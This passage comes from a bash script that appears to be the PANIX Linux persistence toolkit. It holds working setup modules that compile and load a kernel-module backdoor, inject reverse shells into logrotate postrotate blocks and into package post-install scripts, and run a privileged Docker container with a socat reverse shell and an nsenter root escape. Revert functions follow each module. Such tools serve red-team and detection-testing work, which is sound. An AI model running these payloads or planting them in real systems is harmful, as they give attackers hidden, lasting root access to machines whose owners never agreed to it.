				if [[ -f "${filter_file}.bak" ]]; then
					mv "${filter_file}.bak" "$filter_file"
					echo "[+] Restored .lessfilter from backup: $filter_file"
				else
					rm -f "$filter_file"
					echo "[+] Removed malicious .lessfilter: $filter_file"
				fi
				found=1
			fi
		fi

		# Remove LESSOPEN line injected by PANIX from .bashrc
		if [[ -f "$bashrc" ]]; then
			if grep -q 'LESSOPEN.*# PANIX' "$bashrc" 2>/dev/null; then
				sed -i '/LESSOPEN.*# PANIX/d' "$bashrc"
				echo "[+] Removed PANIX LESSOPEN entry from: $bashrc"
				found=1
			fi
		fi
	}

	# Revert lesspipe.sh injection
	revert_lesspipe() {
		local lesspipe_path=""
		for candidate in /usr/bin/lesspipe.sh /usr/bin/lesspipe /usr/local/bin/lesspipe.sh; do
			if [[ -f "$candidate" ]]; then
				lesspipe_path="$candidate"
				break
			fi
		done

		if [[ -n "$lesspipe_path" ]]; then
			if grep -q "# PANIX" "$lesspipe_path" 2>/dev/null; then
				if [[ -f "${lesspipe_path}.bak" ]]; then
					mv "${lesspipe_path}.bak" "$lesspipe_path"
					echo "[+] Restored lesspipe from backup: $lesspipe_path"
				else
					# Remove the injected PANIX lines
					sed -i '/# PANIX/d' "$lesspipe_path"
					sed -i '/nohup setsid bash -c.*>& \/dev\/tcp\//d' "$lesspipe_path"
					echo "[+] Removed injected payload from: $lesspipe_path"
				fi
				found=1
			fi
		fi
	}

	if check_root; then
		echo "[+] Running as root. Reverting less persistence for root and all users."

		# Revert lesspipe.sh (system-wide, root only)
		revert_lesspipe

		# Revert .lessfilter + LESSOPEN for root
		revert_lessfilter "/root"

		# Revert .lessfilter + LESSOPEN for all users in /home
		for user_home in /home/*; do
			if [[ -d "$user_home" ]]; then
				revert_lessfilter "$user_home"
			fi
		done
	else
		echo "[+] Running as non-root. Reverting less persistence for current user."

		# Revert .lessfilter + LESSOPEN for current user
		revert_lessfilter "$HOME"
	fi

	if [[ $found -eq 0 ]]; then
		echo "[-] No PANIX less persistence artifacts found."
	fi

	return 0
}

# Module: setup_lkm.sh
setup_lkm_backdoor() {
	local default=0
	local custom=0
	local ip=""
	local port=""
	local command=""
	local lkm_compile_dir="/tmp/lkm"
	local lkm_name="panix"
	local lkm_source="${lkm_compile_dir}/${lkm_name}.c"
	local lkm_destination="/lib/modules/$(uname -r)/kernel/drivers/${lkm_name}.ko"
	local lkm_path=""

	if ! check_root; then
		echo "Error: This function can only be run as root."
		exit 1
	fi

	usage_lkm_backdoor() {
		echo "Usage: ./panix.sh --lkm [OPTIONS]"
		echo "--examples                   Display command examples"
		echo "--default                    Use default LKM settings"
		echo "  --ip <ip>                    Specify IP address"
		echo "  --port <port>                Specify port number"
		echo "--custom                     Use custom LKM settings"
		echo "  --path <path>                Specify custom kernel module path"
		echo "  --command <command>          Specify custom command to add to LKM"
		echo "--help|-h                    Show this help message"
	}

	while [[ "$1" != "" ]]; do
		case $1 in
			--default )
				default=1
				;;
			--custom )
				custom=1
				;;
			--ip )
				shift
				ip=$1
				;;
			--port )
				shift
				port=$1
				;;
			--command )
				shift
				command=$1
				;;
			--path )
				shift
				lkm_path=$1
				;;
			--examples )
				echo "Examples:"
				echo "--default:"
				echo "sudo ./panix.sh --lkm --default --ip 10.10.10.10 --port 1337"
				echo ""
				echo "--custom:"
				echo "sudo ./panix.sh --lkm --custom --command \"nohup setsid bash -c 'bash -i >& /dev/tcp/10.10.10.10/1337 0>&1'\" --path \"/lib/modules/$(uname -r)/kernel/drivers/custom_lkm.ko\""
				exit 0
				;;
			--help|-h)
				usage_lkm_backdoor
				exit 0
				;;
			* )
				echo "Invalid option for --lkm: $1"
				echo "Try './panix.sh --lkm --help' for more information."
				exit 1
		esac
		shift
	done

	if [[ $default -eq 0 && $custom -eq 0 ]]; then
		echo "Error: Either --default or --custom must be specified."
		echo "Try './panix.sh --lkm --help' for more information."
		exit 1
	fi

	if [[ $default -eq 1 && $custom -eq 1 ]]; then
		echo "Error: --default and --custom cannot be specified together."
		echo "Try './panix.sh --lkm --help' for more information."
		exit 1
	fi

	if ! command -v make &> /dev/null; then
		echo "Error: 'make' is not installed. Please install 'make' or 'build-essential' to use this mechanism."
		echo "For Debian/Ubuntu: sudo apt install build-essential"
		echo "For Fedora/RHEL/CentOS: sudo dnf/yum install make"
		exit 1
	fi

	if ! command -v gcc &> /dev/null; then
		echo "Error: 'gcc' is not installed. Please install 'gcc' to use this mechanism."
		echo "For Debian/Ubuntu: sudo apt install gcc"
		echo "For Fedora/RHEL/CentOS: sudo dnf/yum install gcc"
		exit 1
	fi

	KERNEL_HEADERS="/lib/modules/$(uname -r)/build"
	RESOLVED_HEADERS=$(readlink -f "$KERNEL_HEADERS")

	if [ ! -d "$RESOLVED_HEADERS" ]; then
		echo "Kernel headers not found. Please install the kernel headers for your system."
		echo "For Debian/Ubuntu: sudo apt install linux-headers-\$(uname -r)"
		echo "For Fedora/RHEL/CentOS: sudo dnf/yum install kernel-devel"
		exit 1
	fi

	if [[ $default -eq 1 ]]; then
		if [[ -z $ip || -z $port ]]; then
			echo "Error: --ip and --port must be specified when using --default."
			echo "Try './panix.sh --lkm --help' for more information."
			exit 1
		fi

		# Populate the command for default mode
		# Ensure proper escaping for C string
		command="\"/bin/bash\",\"-c\",\"/bin/nohup /bin/setsid /bin/bash -c '/bin/bash -i >& /dev/tcp/$ip/$port 0>&1'\",NULL"

	elif [[ $custom -eq 1 ]]; then
		if [[ -z $command || -z $lkm_path ]]; then
			echo "Error: --command and --path must be specified when using --custom."
			echo "Try './panix.sh --lkm --help' for more information."
			exit 1
		fi

		# Populate the command for custom mode
		# Ensure proper escaping for C string
		command="\"/bin/bash\",\"-c\",\"$command\",NULL"
		lkm_destination="$lkm_path"
		mkdir -p $(dirname $lkm_destination)
	fi

	mkdir -p ${lkm_compile_dir}

	cat <<-EOF > ${lkm_source}
	#include <linux/module.h>
	#include <linux/kernel.h>
	#include <linux/init.h>
	#include <linux/kthread.h>
	#include <linux/delay.h>
	#include <linux/signal.h>

	static struct task_struct *task;

	static int backdoor_thread(void *arg) {
		allow_signal(SIGKILL);
		while (!kthread_should_stop()) {
			char *argv[] = {$command};
			call_usermodehelper(argv[0], argv, NULL, UMH_WAIT_PROC);
			ssleep(60);
		}
		return 0;
	}

	static int __init lkm_backdoor_init(void) {
		printk(KERN_INFO "Loading LKM backdoor module\\n");
		task = kthread_run(backdoor_thread, NULL, "lkm_backdoor_thread");
		return 0;
	}

	static void __exit lkm_backdoor_exit(void) {
		printk(KERN_INFO "Removing LKM backdoor module\\n");
		if (task) {
			kthread_stop(task);
		}
	}

	module_init(lkm_backdoor_init);
	module_exit(lkm_backdoor_exit);

	MODULE_LICENSE("GPL");
	MODULE_AUTHOR("PANIX");
	MODULE_DESCRIPTION("LKM Backdoor");
	EOF

	# Check if the source file was created
	if [ ! -f "$lkm_source" ]; then
		echo "[-] Failed to create the kernel module source code at $lkm_source"
		exit 1
	else
		echo "[+] Kernel module source code created: $lkm_source"
	fi

	# Create the Makefile
	mkdir -p ${lkm_compile_dir}
cat <<EOF > ${lkm_compile_dir}/Makefile
obj-m += ${lkm_name}.o

all:
	make -C /lib/modules/\$(shell uname -r)/build M=\$(PWD) modules

clean:
	make -C /lib/modules/\$(shell uname -r)/build M=\$(PWD) clean
EOF

	if [ ! -f "${lkm_compile_dir}/Makefile" ]; then
		echo "[-] Failed to create the Makefile at ${lkm_compile_dir}/Makefile"
		exit 1
	else
		echo "[+] Makefile created: ${lkm_compile_dir}/Makefile"
	fi

	# Compile the kernel module using make
	cd ${lkm_compile_dir}
	make

	if [ $? -ne 0 ]; then
		echo "[-] Compilation failed. Exiting."
		exit 1
	fi

	# Copy the compiled module to the destination
	cp ${lkm_compile_dir}/${lkm_name}.ko ${lkm_destination}

	if [ $? -ne 0 ]; then
		echo "[-] Copying module failed. Exiting."
		exit 1
	fi

	echo "[+] Kernel module compiled successfully: ${lkm_destination}"

	sudo insmod ${lkm_destination}
	if [[ $? -ne 0 ]]; then
		echo "[-] Failed to load the kernel module. Check dmesg for errors."
		exit 1
	fi

	# Add kernel module to /etc/modules, /etc/modules-load.d/ and /usr/lib/modules-load.d/
	echo "[+] Adding kernel module to /etc/modules, /etc/modules-load.d/ and /usr/lib/modules-load.d/..."
	if [ -d "/etc/modules-load.d" ]; then
		echo "${lkm_name}" > /etc/modules-load.d/${lkm_name}.conf
	fi

	if [ -d "/usr/lib/modules-load.d" ]; then
		echo "${lkm_name}" > /usr/lib/modules-load.d/${lkm_name}.conf
	fi

	if [ -f "/etc/modules" ]; then
		if ! grep -q "^${lkm_name}$" /etc/modules; then
			echo "${lkm_name}" >> /etc/modules
		fi
	fi

	echo "[+] Kernel module loaded successfully. Check dmesg for the output."
	echo "[+] Kernel module added to /etc/modules, /etc/modules-load.d/ and /usr/lib/modules-load.d/"
	echo "[+] LKM backdoor established!"
}

# Revert Module: revert_lkm.sh
revert_lkm() {
	usage_revert_lkm() {
		echo "Usage: ./panix.sh --revert lkm"
		echo "Reverts any changes made by the setup_lkm_backdoor module."
	}

	if ! check_root; then
		echo "Error: This function can only be run as root."
		return 1
	fi

	local lkm_name="panix"
	local lkm_compile_dir="/tmp/lkm"
	local lkm_destination="/lib/modules/$(uname -r)/kernel/drivers/${lkm_name}.ko"
	local lkm_module_name="${lkm_name}"

	# Unload the kernel module if it is loaded
	if lsmod | grep -q "^${lkm_module_name} "; then
		echo "[+] Unloading kernel module '${lkm_module_name}'..."
		rmmod "${lkm_module_name}"
		if [[ $? -eq 0 ]]; then
			echo "[+] Kernel module '${lkm_module_name}' unloaded successfully."
		else
			echo "[-] Failed to unload kernel module '${lkm_module_name}'."
		fi
	else
		echo "[-] Kernel module '${lkm_module_name}' is not loaded."
	fi

	# Remove the kernel module file
	if [[ -f "${lkm_destination}" ]]; then
		echo "[+] Removing kernel module file '${lkm_destination}'..."
		rm -f "${lkm_destination}"
		if [[ $? -eq 0 ]]; then
			echo "[+] Kernel module file '${lkm_destination}' removed successfully."
		else
			echo "[-] Failed to remove kernel module file '${lkm_destination}'."
		fi
	else
		echo "[-] Kernel module file '${lkm_destination}' not found."
	fi

	# Clean up the compile directory
	if [[ -d "${lkm_compile_dir}" ]]; then
		echo "[+] Removing temporary directory '${lkm_compile_dir}'..."
		rm -rf "${lkm_compile_dir}"
		if [[ $? -eq 0 ]]; then
			echo "[+] Temporary directory '${lkm_compile_dir}' removed successfully."
		else
			echo "[-] Failed to remove temporary directory '${lkm_compile_dir}'."
		fi
	else
		echo "[-] Temporary directory '${lkm_compile_dir}' not found."
	fi

	# Remove panix from /etc/modules, /etc/modules-load.d/panix.conf and /usr/lib/modules-load.d/panix.conf
	echo "[+] Removing panix from /etc/modules, /etc/modules-load.d/ and /usr/lib/modules-load.d/..."
	sed -i '/panix/d' /etc/modules
	rm -f /etc/modules-load.d/panix.conf
	rm -f /usr/lib/modules-load.d/panix.conf

	# Update module dependencies
	echo "[+] Updating module dependencies..."
	depmod -a
	echo "[+] Module dependencies updated."

	return 0
}

# Module: setup_logrotate.sh
setup_logrotate() {
	local default=0
	local custom=0
	local ip=""
	local port=""
	local payload=""
	local target_conf=""

	# Logrotate postrotate/prerotate persistence.
	#
	# Abuses logrotate's postrotate (or prerotate) script blocks to
	# execute a payload whenever logs are rotated. On modern systems,
	# logrotate runs daily via systemd (logrotate.timer) or cron.
	#
	# The payload is injected into an existing logrotate config's
	# postrotate block (e.g. /etc/logrotate.d/rsyslog). The original
	# postrotate commands are preserved — the payload is appended
	# before the existing commands.
	#
	# Root only: /etc/logrotate.d/ is owned by root.
	#
	# To force trigger: sudo logrotate -f /etc/logrotate.conf
	#
	# Ref: man logrotate (postrotate/endscript)

	usage_logrotate() {
		echo "Usage: ./panix.sh --logrotate [OPTIONS]"
		echo "--examples                         Display command examples"
		echo "--default                          Use default reverse shell payload"
		echo "  --ip <ip>                          Specify IP address"
		echo "  --port <port>                      Specify port number"
		echo "  --config <path>                    Target logrotate config (optional, auto-detected)"
		echo "--custom                           Use custom payload"
		echo "  --payload <payload>                Specify custom payload command"
		echo "  --config <path>                    Target logrotate config (optional, auto-detected)"
		echo "--help|-h                          Show this help message"
	}

	while [[ "$1" != "" ]]; do
		case $1 in
			--default )
				default=1
				;;
			--custom )
				custom=1
				;;
			--ip )
				shift
				ip="$1"
				;;
			--port )
				shift
				port="$1"
				;;
			--payload )
				shift
				payload="$1"
				;;
			--config )
				shift
				target_conf="$1"
				;;
			--examples )
				echo "Examples:"
				echo "--default:"
				echo "sudo ./panix.sh --logrotate --default --ip 10.10.10.10 --port 1337"
				echo ""
				echo "--default (specific config):"
				echo "sudo ./panix.sh --logrotate --default --ip 10.10.10.10 --port 1337 --config /etc/logrotate.d/rsyslog"
				echo ""
				echo "--custom:"
				echo "sudo ./panix.sh --logrotate --custom --payload '/tmp/backdoor.sh'"
				exit 0
				;;
			--help|-h )
				usage_logrotate
				exit 0
				;;
			* )
				echo "Invalid option for --logrotate: $1"
				echo "Try './panix.sh --logrotate --help' for more information."
				exit 1
				;;
		esac
		shift
	done

	# Root check
	if ! check_root; then
		echo "Error: This technique requires root privileges."
		echo "Logrotate configs in /etc/logrotate.d/ are owned by root."
		exit 1
	fi

	# Check logrotate is installed
	if ! command -v logrotate &>/dev/null; then
		echo "Error: logrotate is not installed or not in PATH."
		exit 1
	fi

	# Validate arguments
	if [[ $default -eq 1 && $custom -eq 1 ]]; then
		echo "Error: --default and --custom cannot be specified together."
		echo "Try './panix.sh --logrotate --help' for more information."
		exit 1
	fi

	if [[ $default -eq 0 && $custom -eq 0 ]]; then
		echo "Error: Either --default or --custom must be specified."
		echo "Try './panix.sh --logrotate --help' for more information."
		exit 1
	fi

	if [[ $default -eq 1 ]]; then
		if [[ -z $ip || -z $port ]]; then
			echo "Error: --ip and --port must be specified when using --default."
			echo "Try './panix.sh --logrotate --help' for more information."
			exit 1
		fi
		payload="nohup setsid bash -c 'bash -i >& /dev/tcp/${ip}/${port} 0>&1' > /dev/null 2>&1 &"
	fi

	if [[ $custom -eq 1 && -z "$payload" ]]; then
		echo "Error: --payload must be specified when using --custom."
		echo "Try './panix.sh --logrotate --help' for more information."
		exit 1
	fi

	# ================================================================
	# Auto-detect a suitable logrotate config
	# ================================================================
	# Pick a config that already has a postrotate block — we inject
	# into it so it looks natural. Configs that rotate frequently
	# and are present on most systems are preferred.

	if [[ -z "$target_conf" ]]; then
		# Scan /etc/logrotate.d/ — prefer configs with an existing postrotate block
		if [[ -d /etc/logrotate.d ]]; then
			for conf in /etc/logrotate.d/*; do
				if [[ -f "$conf" ]] && grep -q "postrotate" "$conf" 2>/dev/null; then
					target_conf="$conf"
					break
				fi
			done
		fi

		# Fallback: pick any config in the directory
		if [[ -z "$target_conf" && -d /etc/logrotate.d ]]; then
			for conf in /etc/logrotate.d/*; do
				if [[ -f "$conf" ]]; then
					target_conf="$conf"
					break
				fi
			done
		fi

		if [[ -z "$target_conf" ]]; then
			echo "[-] Error: Could not find a suitable logrotate config in /etc/logrotate.d/."
			echo "    Specify one with --config <path>."
			exit 1
		fi

		echo "[*] Auto-detected logrotate config: $target_conf"
	else
		if [[ ! -f "$target_conf" ]]; then
			echo "[-] Warning: '$target_conf' does not exist."
			echo "    It will be created, but logrotate may not process it without"
			echo "    a matching log file path."
		fi
		echo "[*] Target logrotate config: $target_conf"
	fi

	# ================================================================
	# Inject into the logrotate config
	# ================================================================
	# Strategy:
	#   - If the config already has a postrotate block, inject the
	#     payload line right after "postrotate" (before existing cmds).
	#   - If no postrotate block exists, add one before the closing "}"
	#     of the first stanza.
	#
	# Backup the original file first.

	if [[ -f "$target_conf" ]] && ! grep -q "# PANIX" "$target_conf" 2>/dev/null; then
		cp "$target_conf" "${target_conf}.panix.bak"
		echo "[*] Backed up original config to: ${target_conf}.panix.bak"
	fi

	if grep -q "postrotate" "$target_conf" 2>/dev/null; then
		# Inject after the "postrotate" line
		sed -i "/postrotate/a\\
\\t\\t${payload} # PANIX" "$target_conf"
		echo "[+] Injected payload into existing postrotate block."
	else
		# No postrotate block — add one before the last closing "}"
		# Find the last "}" and insert a postrotate block before it
		local last_brace_line
		last_brace_line=$(grep -n "^}" "$target_conf" | tail -1 | cut -d: -f1)

		if [[ -n "$last_brace_line" ]]; then
			sed -i "${last_brace_line}i\\
\\tpostrotate\\
\\t\\t${payload} # PANIX\\
\\tendscript" "$target_conf"
			echo "[+] Added postrotate block with payload."
		else
			echo "[-] Error: Could not find a closing '}' in $target_conf."
			echo "    The config file may have an unexpected format."
			exit 1
		fi
	fi

	echo "[+] Modified logrotate config: $target_conf"

	# ================================================================
	# Validate the config
	# ================================================================

	echo "[*] Validating logrotate configuration..."
	if logrotate -d "$target_conf" &>/dev/null; then
		echo "[+] Logrotate config validation passed."
	else
		echo "[!] Warning: logrotate -d reported issues (may be non-fatal)."
		echo "[!] Check with: logrotate -d $target_conf"
	fi

	# ================================================================
	# Summary
	# ================================================================

	echo ""
	echo "[+] Logrotate persistence established!"
	echo "[*] Config:  $target_conf"
	echo "[*] Payload fires via postrotate every time logs are rotated."
	echo "[*] Logrotate runs daily via systemd (logrotate.timer) or cron."
	echo "[*] To trigger immediately: sudo logrotate -f /etc/logrotate.conf"
}

# Revert Module: revert_logrotate.sh
revert_logrotate() {
	usage_revert_logrotate() {
		echo "Usage: ./panix.sh --revert logrotate"
		echo "Reverts any changes made by the setup_logrotate module."
	}

	if ! check_root; then
		echo "Error: This function can only be run as root."
		return 1
	fi

	local found=0

	# ================================================================
	# Scan all logrotate configs for PANIX artifacts
	# ================================================================
	# Check /etc/logrotate.d/ and /etc/logrotate.conf for injected lines.

	local configs_to_scan=(
		/etc/logrotate.conf
	)

	# Add all files in /etc/logrotate.d/
	if [[ -d /etc/logrotate.d ]]; then
		for conf in /etc/logrotate.d/*; do
			if [[ -f "$conf" ]]; then
				configs_to_scan+=("$conf")
			fi
		done
	fi

	for conf in "${configs_to_scan[@]}"; do
		if [[ -f "$conf" ]] && grep -q "# PANIX" "$conf" 2>/dev/null; then
			# Check if a backup exists — restore it (cleanest revert)
			if [[ -f "${conf}.panix.bak" ]]; then
				mv "${conf}.panix.bak" "$conf"
				echo "[+] Restored logrotate config from backup: $conf"
			else
				# No backup — remove the injected PANIX lines
				# Remove lines containing "# PANIX"
				sed -i '/# PANIX/d' "$conf"

				# If we added a whole postrotate block (postrotate + payload + endscript),
				# check if there's now an empty postrotate/endscript pair and remove it
				if grep -qP '^\s*postrotate\s*$' "$conf" 2>/dev/null; then
					# Check if the postrotate block is now empty
					local in_postrotate=0
					local is_empty=1
					while IFS= read -r line; do
						if echo "$line" | grep -qP '^\s*postrotate\s*$'; then
							in_postrotate=1
							continue
						fi
						if [[ $in_postrotate -eq 1 ]]; then
							if echo "$line" | grep -qP '^\s*endscript\s*$'; then
								break
							fi
							# Check if there's any non-whitespace content
							if echo "$line" | grep -qP '\S'; then
								is_empty=0
								break
							fi
						fi
					done < "$conf"

					if [[ $is_empty -eq 1 ]]; then
						# Remove the empty postrotate/endscript block
						sed -i '/^\s*postrotate\s*$/,/^\s*endscript\s*$/d' "$conf"
						echo "[+] Removed empty postrotate block from: $conf"
					fi
				fi

				echo "[+] Removed PANIX lines from: $conf"
			fi
			found=1
		fi

		# Clean up orphaned backup files
		if [[ -f "${conf}.panix.bak" ]]; then
			rm -f "${conf}.panix.bak"
			echo "[+] Removed orphaned backup: ${conf}.panix.bak"
		fi
	done

	# ================================================================
	# Summary
	# ================================================================

	if [[ $found -eq 0 ]]; then
		echo "[-] No PANIX logrotate persistence artifacts found."
	else
		echo "[+] Logrotate persistence reverted."
	fi

	return 0
}

# Module: setup_malicious_docker_container.sh
setup_malicious_docker_container() {
	local ip=""
	local port=""

	if ! check_root; then
		echo "Error: This function can only be run as root."
		exit 1
	fi

	usage_malicious_docker_container() {
		echo "Usage: ./panix.sh --malicious-container [OPTIONS]"
		echo "--examples                   Display command examples"
		echo "--ip <ip>                    Specify IP address"
		echo "--port <port>                Specify port number"
		echo "--help|-h                    Show this help message"
	}

	while [[ "$1" != "" ]]; do
		case $1 in
			--ip )
				shift
				ip=$1
				;;
			--port )
				shift
				port=$1
				;;
			--help|-h)
				usage_malicious_docker_container
				exit 0
				;;
			--examples )
				echo "Examples:"
				echo "./panix.sh --malicious-container --default --ip 10.10.10.10 --port 1337"
				exit 0
				;;
			* )
				echo "Invalid option for --malicious-container: $1"
				echo "Try './panix.sh --malicious-container --help' for more information."
				exit 1
		esac
		shift
	done

	if [[ -z $ip || -z $port ]]; then
		echo "Error: --ip and --port must be specified."
		echo "Try './panix.sh --malicious-container --help' for more information."
		exit 1
	fi

	if ! docker ps &> /dev/null; then
		echo "Error: Docker daemon is not running or permission denied."
		exit 1
	fi

	# Dockerfile setup and Docker image creation
	DOCKERFILE="/tmp/Dockerfile"
	cat <<-EOF > $DOCKERFILE
	FROM alpine:latest

	RUN apk add --no-cache bash socat sudo util-linux procps

	RUN adduser -D lowprivuser

	RUN echo '#!/bin/bash' > /usr/local/bin/entrypoint.sh \\
		&& echo 'while true; do /bin/bash -c "socat exec:\"/bin/bash\",pty,stderr,setsid,sigint,sane tcp:$ip:$port"; sleep 60; done' >> /usr/local/bin/entrypoint.sh \\
		&& chmod +x /usr/local/bin/entrypoint.sh

	RUN echo '#!/bin/bash' > /usr/local/bin/escape.sh \\
		&& echo 'sudo nsenter -t 1 -m -u -i -n -p -- su -' >> /usr/local/bin/escape.sh \\
		&& chmod +x /usr/local/bin/escape.sh \\
		&& echo 'lowprivuser ALL=(ALL) NOPASSWD: /usr/bin/nsenter' >> /etc/sudoers

	USER lowprivuser

	ENTRYPOINT ["/usr/local/bin/entrypoint.sh"]
	EOF

	# Building and running the Docker container
	docker build -t malicious-container -f $DOCKERFILE . && \
	docker run -d --name malicious-container --privileged --pid=host malicious-container

	echo "[+] Malicious Docker container created and running."
	echo "[+] Reverse shell is executed every minute."
	echo "[+] To escape the container with root privileges, run '/usr/local/bin/escape.sh'."
	echo "[+] Docker container persistence established!" 
}

# Revert Module: revert_malicious_docker_container.sh
revert_malicious_container() {
	usage_revert_malicious_container() {
		echo "Usage: ./panix.sh --revert malicious-container"
		echo "Reverts any changes made by the setup_malicious_docker_container module."
	}

	# Check if Docker is available
	if ! docker ps &> /dev/null; then
		echo "Error: Docker daemon is not running or permission denied."
		return 1
	fi

	# Stop and remove the malicious container
	if docker ps -a --format '{{.Names}}' | grep -q '^malicious-container$'; then
		echo "[+] Stopping and removing the 'malicious-container'..."
		docker stop malicious-container >/dev/null 2>&1
		docker rm malicious-container >/dev/null 2>&1
		echo "[+] Container 'malicious-container' stopped and removed."
	else
		echo "[-] Container 'malicious-container' not found. No action needed."
	fi

	# Remove the Docker image
	if docker images -q malicious-container > /dev/null 2>&1; then
		echo "[+] Removing Docker image 'malicious-container'..."
		docker rmi malicious-container -f >/dev/null 2>&1
		echo "[+] Docker image 'malicious-container' removed."
	else
		echo "[-] Docker image 'malicious-container' not found. No action needed."
	fi

	# Remove the Dockerfile
	DOCKERFILE="/tmp/Dockerfile"
	if [[ -f "$DOCKERFILE" ]]; then
		echo "[+] Removing Dockerfile at $DOCKERFILE..."
		rm -f "$DOCKERFILE"
		echo "[+] Dockerfile removed."
	else
		echo "[-] Dockerfile at $DOCKERFILE not found. No action needed."
	fi

	return 0
}

# Module: setup_malicious_package.sh
setup_malicious_package() {
	local ip=""
	local port=""
	local mechanism=""
	local os_version=""
	local architecture=""

	if ! check_root; then
		echo "Error: This function can only be run as root."
		exit 1
	fi

	usage_malicious_package() {
		echo "Usage: ./setup.sh --malicious-package [OPTIONS]"
		echo "--examples            Display command examples"
		echo "--ip <ip>             Specify IP address"
		echo "--port <port>         Specify port number"
		echo "--rpm                 Use RPM package manager"
		echo "--dpkg                Use DPKG package manager"
		echo "--help|-h             Show this help message"
	}

	while [[ "$1" != "" ]]; do
		case $1 in
			--ip )
				shift
				ip="$1"
				;;
			--port )
				shift
				port="$1"
				;;
			--rpm )
				mechanism="$1"
				;;
			--dpkg )
				mechanism="$1"
				;;
			--examples )
				echo "Example:"
				echo "sudo ./panix.sh --malicious-package --ip 10.10.10.10 --port 1337 --rpm | --dpkg"
				exit 0
				;;
			--help | -h )
				usage_malicious_package
				exit 0
				;;
			* )
				echo "Invalid option: $1"
				echo "Try './setup.sh --malicious-package --help' for more information."
				exit 1
		esac
		shift
	done

	if [[ -z $ip || -z $port || -z $mechanism ]]; then
		echo "Error: --ip, --port, and one of --rpm or --dpkg must be specified."
		echo "Try './setup.sh --malicious-package --help' for more information."
		exit 1
	fi

	case $mechanism in
		--rpm )
			if ! command -v rpm &> /dev/null; then
					echo "Warning: RPM does not seem to be available. It might not work."
					return 1
			fi

			if ! command -v rpmbuild &> /dev/null; then
					echo "Error: rpmbuild is not installed."
					exit 1
			fi

			# Ensure the directory structure exists
			mkdir -p ~/rpmbuild/SPECS
			mkdir -p ~/rpmbuild/BUILD
			mkdir -p ~/rpmbuild/RPMS
			mkdir -p ~/rpmbuild/SOURCES
			mkdir -p ~/rpmbuild/SRPMS

			# RPM package setup
			PACKAGE_NAME="panix"
			PACKAGE_VERSION="1.0"
			cat <<-EOF > ~/rpmbuild/SPECS/${PACKAGE_NAME}.spec
			Name: ${PACKAGE_NAME}
			Version: ${PACKAGE_VERSION}
			Release: 1%{?dist}
			Summary: RPM package with payload script
			License: MIT

			%description
			RPM package with a payload script that executes a reverse shell.

			%prep
			# No need to perform any preparation actions

			%install
			# Create directories
			mkdir -p %{buildroot}/usr/bin

			%files
			# No need to specify any files here since the payload is embedded

			%post
			# Trigger payload after installation
			nohup setsid bash -c 'bash -i >& /dev/tcp/${ip}/${port} 0>&1' &

			%clean
			rm -rf %{buildroot}

			%changelog
			* $(date +'%a %b %d %Y') John Doe <john.doe@example.com> 1.0-1
			- Initial package creation
			EOF
			# Build RPM package
			rpmbuild -bb ~/rpmbuild/SPECS/${PACKAGE_NAME}.spec

			# Install RPM package with forced overwrite
			VER=$(grep VERSION_ID /etc/os-release | cut -d '"' -f 2 | cut -d '.' -f 1)
			rpm -i --force ~/rpmbuild/RPMS/x86_64/${PACKAGE_NAME}-1.0-1.el${VER}.x86_64.rpm
			mv ~/rpmbuild/RPMS/x86_64/${PACKAGE_NAME}-1.0-1.el${VER}.x86_64.rpm /var/lib/rpm/${PACKAGE_NAME}.rpm
			rm -rf /root/rpmbuild
			# Add crontab entry for the current user
			echo "*/1 * * * * rpm -i --force /var/lib/rpm/${PACKAGE_NAME}.rpm > /dev/null 2>&1" | crontab -
			;;

		--dpkg )

			if ! command -v dpkg &> /dev/null; then
				echo "Warning: DPKG does not seem to be available. It might not work."
			fi

			# DPKG package setup
			PACKAGE_NAME="panix"
			PACKAGE_VERSION="1.0"
			DEB_DIR="${PACKAGE_NAME}/DEBIAN"
			PAYLOAD="#!/bin/sh\nnohup setsid bash -c 'bash -i >& /dev/tcp/${ip}/${port} 0>&1' &"

			# Create directory structure
			mkdir -p ${DEB_DIR}

			# Write postinst script
			echo -e "${PAYLOAD}" > ${DEB_DIR}/postinst
			chmod +x ${DEB_DIR}/postinst

			# Write control file
			echo "Package: ${PACKAGE_NAME}" > ${DEB_DIR}/control
			echo "Version: ${PACKAGE_VERSION}" >> ${DEB_DIR}/control
			echo "Architecture: all" >> ${DEB_DIR}/control
			echo "Maintainer: https://github.com/Aegrah/PANIX" >> ${DEB_DIR}/control
			echo "Description: This malicious package was added through PANIX" >> ${DEB_DIR}/control

			# Build the .deb package
			dpkg-deb --build ${PACKAGE_NAME}

			# Install the .deb package
			dpkg -i ${PACKAGE_NAME}.deb

			rm -rf ${PACKAGE_NAME}
			rm -rf ${DEB_DIR}

			# Add crontab entry for the current user
			echo "*/1 * * * * /var/lib/dpkg/info/${PACKAGE_NAME}.postinst configure > /dev/null 2>&1" | crontab -
			;;

		* )
			echo "Invalid mechanism specified."
			exit 1
			;;
	esac
	echo "[+] Malicious package persistence established."
}

# Revert Module: revert_malicious_package.sh
revert_malicious_package() {
	usage_revert_malicious_package() {
		echo "Usage: ./panix.sh --revert malicious-package"
		echo "Reverts any changes made by the setup_malicious_package module."
	}

	echo "[+] Reverting malicious package..."

	if ! check_root; then
		echo "Error: This function can only be run as root."
		return 1
	fi

	local mechanism=""
	local PACKAGE_NAME="panix"

	# Detect if RPM or DPKG was used
	if command -v rpm &> /dev/null && rpm -qa | grep -q "^${PACKAGE_NAME}"; then
		mechanism="rpm"
	elif command -v dpkg &> /dev/null && dpkg -l | grep -q "^ii  ${PACKAGE_NAME} "; then
		mechanism="dpkg"
	else
		echo "[-] Malicious package '${PACKAGE_NAME}' not found via RPM or DPKG. No action needed."
	fi

	if [[ "$mechanism" == "rpm" ]]; then
		echo "[+] Removing RPM package '${PACKAGE_NAME}'..."
		rpm -e --noscripts "${PACKAGE_NAME}"
		if [[ $? -eq 0 ]]; then
			echo "[+] RPM package '${PACKAGE_NAME}' removed successfully."
		else
			echo "[-] Failed to remove RPM package '${PACKAGE_NAME}'."
		fi

		# Remove the RPM file from /var/lib/rpm
		if [[ -f "/var/lib/rpm/${PACKAGE_NAME}.rpm" ]]; then
			echo "[+] Removing RPM file '/var/lib/rpm/${PACKAGE_NAME}.rpm'..."
			rm -f "/var/lib/rpm/${PACKAGE_NAME}.rpm"
			echo "[+] RPM file removed."
		else
			echo "[-] RPM file '/var/lib/rpm/${PACKAGE_NAME}.rpm' not found."
		fi

	elif [[ "$mechanism" == "dpkg" ]]; then
		echo "[+] Removing DPKG package '${PACKAGE_NAME}'..."
		dpkg --purge "${PACKAGE_NAME}"
		if [[ $? -eq 0 ]]; then
			echo "[+] DPKG package '${PACKAGE_NAME}' removed successfully."
		else
